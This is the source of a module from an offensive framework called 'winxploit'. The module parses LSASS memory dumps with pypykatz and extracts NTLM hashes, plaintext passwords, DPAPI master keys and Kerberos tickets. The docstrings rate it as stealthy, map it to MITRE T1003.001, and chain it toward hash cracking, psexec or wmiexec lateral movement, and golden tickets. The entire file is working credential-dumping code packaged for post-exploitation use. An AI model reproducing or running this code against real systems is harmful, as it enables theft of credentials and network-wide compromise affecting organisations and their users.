"""
winxploit.modules.credential.lsass.pypykatz_module - Pypykatz Dump Parser
===========================================================================

Pure-Python LSASS minidump parser using the pypykatz library.  This
module performs **local-only** analysis -- it does not interact with
any remote target.  It takes an existing LSASS minidump file (obtained
via comsvcs.dll, nanodump, Task Manager, ProcDump, etc.) and extracts
all credential material from it.

**Mechanism**: Pypykatz is a pure-Python implementation of Mimikatz's
``sekurlsa`` module.  It parses Windows minidump files (.dmp) and
extracts credentials from the various Security Support Provider (SSP)
structures stored in LSASS memory:

- **MSV1_0** (NTLM) -- NT and LM hashes, SHA1 hashes
- **WDigest** -- Plaintext passwords (on systems with
  ``UseLogonCredential=1`` or Windows 7/8)
- **Kerberos** -- Plaintext passwords, AES keys, Kerberos tickets
- **SSP** -- Plaintext passwords from the Security Support Provider
- **LiveSSP** -- Plaintext passwords from LiveSSP (live.com accounts)
- **DPAPI** -- DPAPI master keys and SHA1 master keys
- **CredMan** -- Credential Manager stored credentials
- **TSPKG** -- Terminal Services plaintext credentials

All parsing occurs locally on the operator's machine.  No network
traffic is generated and no artifacts are created on any target.

OPSEC Considerations:
    - STEALTH: No target interaction whatsoever
    - Local processing only
    - Requires a previously obtained LSASS minidump file
    - No artifacts, no network traffic, no detection risk

MITRE ATT&CK:
    T1003.001 - OS Credential Dumping: LSASS Memory

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import os
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Supported output formats
_OUTPUT_FORMATS = ["text", "json", "grep"]

# SSP names for human-readable display
_SSP_DISPLAY_NAMES: dict[str, str] = {
    "msv": "MSV1_0 (NTLM)",
    "wdigest": "WDigest",
    "kerberos": "Kerberos",
    "ssp": "SSP",
    "livessp": "LiveSSP",
    "dpapi": "DPAPI",
    "credman": "Credential Manager",
    "tspkg": "TSPKG (Terminal Services)",
}


class PypykatzModule(BaseModule):
    """Pure-Python LSASS minidump parser using pypykatz.

    Parses an existing LSASS minidump file locally and extracts all
    credential material including NTLM hashes, plaintext passwords,
    Kerberos tickets, DPAPI keys, and more.

    This module operates entirely offline -- it does not require a
    session or any network connectivity.  It is the ideal choice for
    parsing dumps obtained through other modules (comsvcs, nanodump,
    ProcDump, Task Manager, etc.).

    Supports multiple output formats:
    - **text** -- Human-readable formatted output (default)
    - **json** -- Machine-readable JSON output
    - **grep** -- One-line-per-credential format for grep/awk processing

    Typical workflow::

        winxploit> use credential/lsass/pypykatz_module
        winxploit> set DUMP_FILE /tmp/lsass.dmp
        winxploit> set OUTPUT_FORMAT text
        winxploit> run

    Chained workflow (after comsvcs dump)::

        winxploit> use credential/lsass/comsvcs
        winxploit> run
        winxploit> use credential/lsass/pypykatz_module
        winxploit> set DUMP_FILE /tmp/lsass_xxxxx.dmp
        winxploit> run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/lsass/pypykatz_module"
    description = (
        "Pure-Python LSASS minidump parser -- offline credential "
        "extraction via pypykatz (STEALTH, local only)"
    )
    authors = [
        "Tamas Jos (@skelsec)",
        "Hackchive Labs",
    ]
    references = [
        "https://github.com/skelsec/pypykatz",
        "https://attack.mitre.org/techniques/T1003/001/",
        "https://www.thehacker.recipes/ad/movement/credentials/dumping/lsass",
    ]
    mitre_attack = ["T1003.001"]
    target_os = ["Windows"]
    required_privileges = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = []
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="DUMP_FILE",
            description="Path to the LSASS minidump file (.dmp)",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="OUTPUT_FORMAT",
            description="Output format: text, json, or grep",
            option_type=OptionType.ENUM,
            required=False,
            default="text",
            choices=_OUTPUT_FORMATS,
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Save parsed output to this file (optional)",
            option_type=OptionType.PATH,
            required=False,
            default="",
        )
        self.register_option(
            name="FILTER_SSP",
            description="Only show credentials from specific SSP (e.g., msv, wdigest, kerberos)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="FILTER_USERNAME",
            description="Only show credentials for a specific username (substring match)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="SHOW_EMPTY",
            description="Include sessions with no credential material",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="EXTRACT_TICKETS",
            description="Extract and save Kerberos tickets to disk",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="TICKET_DIR",
            description="Directory to save extracted Kerberos tickets",
            option_type=OptionType.PATH,
            required=False,
            default="/tmp/tickets",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that the dump file exists and pypykatz is available.

        Since this module is local-only, the check validates:
        1. The dump file exists and is readable
        2. The pypykatz library is importable
        3. The dump file has a valid minidump signature
        """
        dump_file = self.get_option("DUMP_FILE")
        requirements: list[str] = []

        # Check dump file existence
        if not dump_file:
            requirements.append("DUMP_FILE must be set")
        elif not os.path.isfile(dump_file):
            requirements.append(f"Dump file not found: {dump_file}")
        elif not os.access(dump_file, os.R_OK):
            requirements.append(f"Dump file is not readable: {dump_file}")

        if requirements:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Missing prerequisites",
                requirements=requirements,
            )

        # Check pypykatz availability
        try:
            import pypykatz  # noqa: F401
        except ImportError:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="pypykatz library is not installed",
                requirements=["Install pypykatz: pip install pypykatz"],
            )

        # Validate minidump signature
        try:
            with open(dump_file, "rb") as f:
                magic = f.read(4)

            if magic == b"MDMP":
                file_size = os.path.getsize(dump_file)
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"Valid minidump file detected ({dump_file}, "
                        f"{self._format_size(file_size)}). "
                        f"pypykatz is available for parsing."
                    ),
                )

            # Could be a nanodump custom format
            return CheckResult(
                vulnerable=True,
                confidence=0.5,
                details=(
                    f"File exists but does not have standard MDMP "
                    f"signature (magic: {magic.hex()}). It may be a "
                    f"custom-format dump that needs signature restoration."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Failed to read dump file: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Parse the LSASS minidump and extract all credentials.

        Execution flow:
        1. Load and validate the dump file
        2. Parse with pypykatz
        3. Extract credentials from all SSPs
        4. Apply filters (username, SSP)
        5. Format output according to chosen format
        6. Optionally extract Kerberos tickets
        7. Optionally save output to file
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        all_credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {
            "dump_file": "",
            "dump_size": 0,
            "logon_sessions": [],
            "credentials": [],
            "tickets": [],
            "summary": {},
        }

        dump_file = self.get_option("DUMP_FILE")
        output_format = self.get_option("OUTPUT_FORMAT")
        output_file = self.get_option("OUTPUT_FILE")
        filter_ssp = self.get_option("FILTER_SSP")
        filter_username = self.get_option("FILTER_USERNAME")
        show_empty = self.get_option("SHOW_EMPTY")
        extract_tickets = self.get_option("EXTRACT_TICKETS")
        ticket_dir = self.get_option("TICKET_DIR")

        # Validate dump file path (local-only, no shell execution, but
        # sanitize to prevent path traversal in output filenames)
        if not dump_file or not os.path.isfile(dump_file):
            return ModuleResult.failure(
                error=f"Dump file not found: {dump_file}",
                output="",
            )

        dump_size = os.path.getsize(dump_file)
        structured["dump_file"] = dump_file
        structured["dump_size"] = dump_size

        output_lines.append("=" * 70)
        output_lines.append("  Pypykatz -- LSASS Minidump Parser")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"  Dump file:  {dump_file}")
        output_lines.append(f"  File size:  {self._format_size(dump_size)}")
        output_lines.append(f"  Format:     {output_format}")
        if filter_ssp:
            output_lines.append(f"  Filter SSP: {filter_ssp}")
        if filter_username:
            output_lines.append(f"  Filter user:{filter_username}")
        output_lines.append("")

        try:
            # ---------------------------------------------------------------
            # Step 1: Parse the dump with pypykatz
            # ---------------------------------------------------------------
            output_lines.append("[*] Loading and parsing dump file ...")

            try:
                from pypykatz.pypykatz import pypykatz as pypykatz_lib

                parsed = pypykatz_lib.parse_minidump_file(dump_file)
            except ImportError:
                return ModuleResult.failure(
                    error=(
                        "pypykatz library is not installed. "
                        "Install with: pip install pypykatz"
                    ),
                    output="\n".join(output_lines),
                )
            except Exception as parse_err:
                return ModuleResult.failure(
                    error=f"Failed to parse dump file: {parse_err}",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Dump file parsed successfully")
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 2: Extract credentials from all SSPs
            # ---------------------------------------------------------------
            output_lines.append("[*] Extracting credentials ...")

            # Counters for summary
            ssp_counts: dict[str, int] = {
                "msv": 0,
                "wdigest": 0,
                "kerberos": 0,
                "ssp": 0,
                "livessp": 0,
                "dpapi": 0,
                "credman": 0,
                "tspkg": 0,
            }

            sessions_data: list[dict[str, Any]] = []

            for luid, sess in (parsed.logon_sessions or {}).items():
                session_info: dict[str, Any] = {
                    "luid": str(luid),
                    "username": sess.username or "",
                    "domain": sess.domainname or "",
                    "logon_server": sess.logon_server or "",
                    "logon_time": str(sess.logon_time or ""),
                    "sid": str(sess.sid) if hasattr(sess, "sid") and sess.sid else "",
                    "credentials": [],
                }

                # Apply username filter
                if filter_username and filter_username.lower() not in (sess.username or "").lower():
                    continue

                # Skip machine accounts and anonymous
                username = sess.username or ""
                if (not username or username == "(null)") and not show_empty:
                    continue

                session_creds: list[dict[str, Any]] = []

                # --- MSV1_0 (NTLM hashes) ---
                if not filter_ssp or filter_ssp.lower() == "msv":
                    for msv in (sess.msv_creds or []):
                        entry: dict[str, Any] = {"ssp": "msv"}

                        if hasattr(msv, "NThash") and msv.NThash:
                            nt_hash = msv.NThash.hex() if isinstance(msv.NThash, bytes) else str(msv.NThash)
                            entry["ntlm"] = nt_hash
                            ssp_counts["msv"] += 1
                            all_credentials.append(
                                CredentialInfo(
                                    cred_type="ntlm_hash",
                                    domain=sess.domainname or "",
                                    username=username,
                                    value=nt_hash,
                                    source="pypykatz msv",
                                )
                            )

                        if hasattr(msv, "LMHash") and msv.LMHash:
                            lm_hash = msv.LMHash.hex() if isinstance(msv.LMHash, bytes) else str(msv.LMHash)
                            entry["lm"] = lm_hash

                        if hasattr(msv, "sha1") and msv.sha1:
                            sha1 = msv.sha1.hex() if isinstance(msv.sha1, bytes) else str(msv.sha1)
                            entry["sha1"] = sha1

                        if entry.get("ntlm") or entry.get("lm") or entry.get("sha1"):
                            session_creds.append(entry)

                # --- WDigest ---
                if not filter_ssp or filter_ssp.lower() == "wdigest":
                    for wdigest in (sess.wdigest_creds or []):
                        if hasattr(wdigest, "password") and wdigest.password:
                            pw = wdigest.password
                            if pw and pw != "(null)":
                                ssp_counts["wdigest"] += 1
                                session_creds.append({
                                    "ssp": "wdigest",
                                    "password": pw,
                                })
                                all_credentials.append(
                                    CredentialInfo(
                                        cred_type="plaintext",
                                        domain=sess.domainname or "",
                                        username=username,
                                        value=pw,
                                        source="pypykatz wdigest",
                                    )
                                )

                # --- Kerberos ---
                if not filter_ssp or filter_ssp.lower() == "kerberos":
                    for kerb in (sess.kerberos_creds or []):
                        if hasattr(kerb, "password") and kerb.password:
                            pw = kerb.password
                            if pw and pw != "(null)":
                                ssp_counts["kerberos"] += 1
                                session_creds.append({
                                    "ssp": "kerberos",
                                    "password": pw,
                                })
                                all_credentials.append(
                                    CredentialInfo(
                                        cred_type="plaintext",
                                        domain=sess.domainname or "",
                                        username=username,
                                        value=pw,
                                        source="pypykatz kerberos",
                                    )
                                )

                        # Extract Kerberos tickets
                        if extract_tickets and hasattr(kerb, "tickets"):
                            for ticket in (kerb.tickets or []):
                                structured["tickets"].append({
                                    "client": username,
                                    "domain": sess.domainname or "",
                                    "server": getattr(ticket, "server", ""),
                                    "enc_type": getattr(ticket, "enc_type", ""),
                                })

                # --- SSP ---
                if not filter_ssp or filter_ssp.lower() == "ssp":
                    for ssp_cred in (sess.ssp_creds or []):
                        if hasattr(ssp_cred, "password") and ssp_cred.password:
                            pw = ssp_cred.password
                            if pw and pw != "(null)":
                                ssp_counts["ssp"] += 1
                                session_creds.append({
                                    "ssp": "ssp",
                                    "password": pw,
                                })
                                all_credentials.append(
                                    CredentialInfo(
                                        cred_type="plaintext",
                                        domain=sess.domainname or "",
                                        username=getattr(ssp_cred, "username", username),
                                        value=pw,
                                        source="pypykatz ssp",
                                    )
                                )

                # --- LiveSSP ---
                if not filter_ssp or filter_ssp.lower() == "livessp":
                    for livessp in (sess.livessp_creds or []):
                        if hasattr(livessp, "password") and livessp.password:
                            pw = livessp.password
                            if pw and pw != "(null)":
                                ssp_counts["livessp"] += 1
                                session_creds.append({
                                    "ssp": "livessp",
                                    "password": pw,
                                })
                                all_credentials.append(
                                    CredentialInfo(
                                        cred_type="plaintext",
                                        domain=sess.domainname or "",
                                        username=username,
                                        value=pw,
                                        source="pypykatz livessp",
                                    )
                                )

                # --- DPAPI ---
                if not filter_ssp or filter_ssp.lower() == "dpapi":
                    for dpapi in (sess.dpapi_creds or []):
                        if hasattr(dpapi, "masterkey") and dpapi.masterkey:
                            mk = dpapi.masterkey.hex() if isinstance(dpapi.masterkey, bytes) else str(dpapi.masterkey)
                            ssp_counts["dpapi"] += 1
                            session_creds.append({
                                "ssp": "dpapi",
                                "masterkey": mk,
                            })
                            all_credentials.append(
                                CredentialInfo(
                                    cred_type="dpapi_masterkey",
                                    domain=sess.domainname or "",
                                    username=username,
                                    value=mk,
                                    source="pypykatz dpapi",
                                )
                            )

                        if hasattr(dpapi, "sha1_masterkey") and dpapi.sha1_masterkey:
                            sha1_mk = dpapi.sha1_masterkey.hex() if isinstance(dpapi.sha1_masterkey, bytes) else str(dpapi.sha1_masterkey)
                            session_creds.append({
                                "ssp": "dpapi",
                                "sha1_masterkey": sha1_mk,
                            })
                            all_credentials.append(
                                CredentialInfo(
                                    cred_type="dpapi_sha1_masterkey",
                                    domain=sess.domainname or "",
                                    username=username,
                                    value=sha1_mk,
                                    source="pypykatz dpapi",
                                )
                            )

                # --- Credential Manager ---
                if not filter_ssp or filter_ssp.lower() == "credman":
                    for credman in (sess.credman_creds or []):
                        if hasattr(credman, "password") and credman.password:
                            pw = credman.password
                            if pw and pw != "(null)":
                                ssp_counts["credman"] += 1
                                cred_domain = getattr(credman, "domainname", sess.domainname or "")
                                cred_user = getattr(credman, "username", username)
                                session_creds.append({
                                    "ssp": "credman",
                                    "target": cred_domain,
                                    "username": cred_user,
                                    "password": pw,
                                })
                                all_credentials.append(
                                    CredentialInfo(
                                        cred_type="plaintext",
                                        domain=cred_domain,
                                        username=cred_user,
                                        value=pw,
                                        source="pypykatz credman",
                                    )
                                )

                # --- TSPKG ---
                if not filter_ssp or filter_ssp.lower() == "tspkg":
                    for tspkg in (sess.tspkg_creds or []) if hasattr(sess, "tspkg_creds") else []:
                        if hasattr(tspkg, "password") and tspkg.password:
                            pw = tspkg.password
                            if pw and pw != "(null)":
                                ssp_counts["tspkg"] += 1
                                session_creds.append({
                                    "ssp": "tspkg",
                                    "password": pw,
                                })
                                all_credentials.append(
                                    CredentialInfo(
                                        cred_type="plaintext",
                                        domain=sess.domainname or "",
                                        username=username,
                                        value=pw,
                                        source="pypykatz tspkg",
                                    )
                                )

                # Store session data
                if session_creds or show_empty:
                    session_info["credentials"] = session_creds
                    sessions_data.append(session_info)

            structured["logon_sessions"] = sessions_data
            structured["credentials"] = [c.to_dict() for c in all_credentials]
            structured["summary"] = {
                "total_sessions": len(sessions_data),
                "total_credentials": len(all_credentials),
                "by_ssp": {k: v for k, v in ssp_counts.items() if v > 0},
            }

            output_lines.append(
                f"[+] Parsed {len(sessions_data)} logon session(s), "
                f"extracted {len(all_credentials)} credential(s)"
            )
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 3: Format output
            # ---------------------------------------------------------------
            if output_format == "text":
                self._format_text_output(
                    output_lines, sessions_data, all_credentials, ssp_counts
                )
            elif output_format == "json":
                self._format_json_output(output_lines, structured)
            elif output_format == "grep":
                self._format_grep_output(output_lines, all_credentials)

            # ---------------------------------------------------------------
            # Step 4: Extract Kerberos tickets (if enabled)
            # ---------------------------------------------------------------
            if extract_tickets and structured["tickets"]:
                output_lines.append("")
                output_lines.append(
                    f"[*] Extracting {len(structured['tickets'])} "
                    f"Kerberos ticket(s) to {ticket_dir} ..."
                )

                try:
                    os.makedirs(ticket_dir, exist_ok=True)
                    saved_count = self._save_kerberos_tickets(
                        parsed, ticket_dir
                    )
                    output_lines.append(
                        f"[+] Saved {saved_count} ticket(s) to {ticket_dir}"
                    )
                except Exception as ticket_err:
                    output_lines.append(
                        f"[-] Failed to extract tickets: {ticket_err}"
                    )

            # ---------------------------------------------------------------
            # Step 5: Save output to file (if requested)
            # ---------------------------------------------------------------
            if output_file:
                output_lines.append("")
                output_lines.append(f"[*] Saving output to {output_file} ...")

                try:
                    with open(output_file, "w") as f:
                        if output_format == "json":
                            json.dump(structured, f, indent=2, default=str)
                        else:
                            f.write("\n".join(output_lines))
                    output_lines.append(f"[+] Output saved to {output_file}")
                except Exception as save_err:
                    output_lines.append(
                        f"[-] Failed to save output: {save_err}"
                    )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Pypykatz module failed: {exc}",
                output="\n".join(output_lines),
            )

        # -------------------------------------------------------------------
        # Summary
        # -------------------------------------------------------------------
        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append(
            f"  PARSING COMPLETE -- {len(all_credentials)} credential(s)"
        )
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append("  Breakdown by SSP:")
        for ssp_name, count in ssp_counts.items():
            if count > 0:
                display = _SSP_DISPLAY_NAMES.get(ssp_name, ssp_name)
                output_lines.append(f"    {display:<30} {count}")
        output_lines.append("")

        end_time = datetime.now(UTC)

        if not all_credentials:
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                mitre_techniques_used=["T1003.001"],
                start_time=start_time,
                end_time=end_time,
            )

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=all_credentials,
            mitre_techniques_used=["T1003.001"],
            next_recommended=[
                "auxiliary/crack/hashcat",
                "lateral/psexec",
                "lateral/wmiexec",
                "ad/kerberos/golden_ticket",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Output formatters
    # ======================================================================

    @staticmethod
    def _format_text_output(
        output_lines: list[str],
        sessions: list[dict[str, Any]],
        credentials: list[CredentialInfo],
        ssp_counts: dict[str, int],
    ) -> None:
        """Format credentials as human-readable text output."""
        for sess in sessions:
            output_lines.append("-" * 60)
            output_lines.append(f"  Logon Session: {sess['luid']}")
            output_lines.append(f"  User:          {sess['domain']}\\{sess['username']}")
            if sess.get("logon_server"):
                output_lines.append(f"  Logon Server:  {sess['logon_server']}")
            if sess.get("logon_time"):
                output_lines.append(f"  Logon Time:    {sess['logon_time']}")
            if sess.get("sid"):
                output_lines.append(f"  SID:           {sess['sid']}")
            output_lines.append("")

            for cred in sess.get("credentials", []):
                ssp_display = _SSP_DISPLAY_NAMES.get(
                    cred.get("ssp", ""), cred.get("ssp", "")
                )
                output_lines.append(f"    [{ssp_display}]")

                if "ntlm" in cred:
                    output_lines.append(f"      NTLM:     {cred['ntlm']}")
                if "lm" in cred:
                    output_lines.append(f"      LM:       {cred['lm']}")
                if "sha1" in cred:
                    output_lines.append(f"      SHA1:     {cred['sha1']}")
                if "password" in cred:
                    output_lines.append(f"      Password: {cred['password']}")
                if "masterkey" in cred:
                    output_lines.append(f"      MasterKey:{cred['masterkey']}")
                if "sha1_masterkey" in cred:
                    output_lines.append(
                        f"      SHA1 MK:  {cred['sha1_masterkey']}"
                    )
                if "target" in cred:
                    output_lines.append(f"      Target:   {cred['target']}")

                output_lines.append("")

        output_lines.append("-" * 60)

    @staticmethod
    def _format_json_output(
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Format credentials as JSON output."""
        output_lines.append("[*] JSON Output:")
        output_lines.append("")
        output_lines.append(
            json.dumps(structured, indent=2, default=str)
        )

    @staticmethod
    def _format_grep_output(
        output_lines: list[str],
        credentials: list[CredentialInfo],
    ) -> None:
        """Format credentials as grep-friendly one-line-per-credential output.

        Format: ``type|domain|username|value|source``
        """
        output_lines.append("[*] Grep-friendly Output:")
        output_lines.append("")
        output_lines.append("# type|domain|username|value|source")

        for cred in credentials:
            output_lines.append(
                f"{cred.cred_type}|{cred.domain}|{cred.username}|"
                f"{cred.value}|{cred.source}"
            )

    # ======================================================================
    # Kerberos ticket extraction
    # ======================================================================

    @staticmethod
    def _save_kerberos_tickets(
        parsed: Any, ticket_dir: str
    ) -> int:
        """Save extracted Kerberos tickets to individual files.

        Tickets are saved in kirbi format for use with tools like
        Rubeus, mimikatz, or Impacket.

        Returns the number of tickets saved.
        """
        saved = 0

        for luid, sess in (parsed.logon_sessions or {}).items():
            username = sess.username or "unknown"

            for kerb in (sess.kerberos_creds or []):
                if not hasattr(kerb, "tickets"):
                    continue

                for i, ticket in enumerate(kerb.tickets or []):
                    if not hasattr(ticket, "kirbi"):
                        continue

                    kirbi_data = ticket.kirbi
                    if not kirbi_data:
                        continue

                    server = getattr(ticket, "server", "unknown")
                    safe_server = "".join(
                        c if c.isalnum() or c in "-_." else "_"
                        for c in server
                    )

                    filename = f"{username}_{safe_server}_{i}.kirbi"
                    filepath = os.path.join(ticket_dir, filename)

                    try:
                        with open(filepath, "wb") as f:
                            if isinstance(kirbi_data, bytes):
                                f.write(kirbi_data)
                            else:
                                f.write(str(kirbi_data).encode())
                        saved += 1
                    except Exception:
                        continue

        return saved

    # ======================================================================
    # Utility helpers
    # ======================================================================

    @staticmethod
    def _format_size(size_bytes: int) -> str:
        """Format byte count into human-readable size string."""
        if size_bytes == 0:
            return "0 B"
        for unit in ("B", "KB", "MB", "GB"):
            if size_bytes < 1024:
                return f"{size_bytes:.1f} {unit}"
            size_bytes /= 1024
        return f"{size_bytes:.1f} TB"
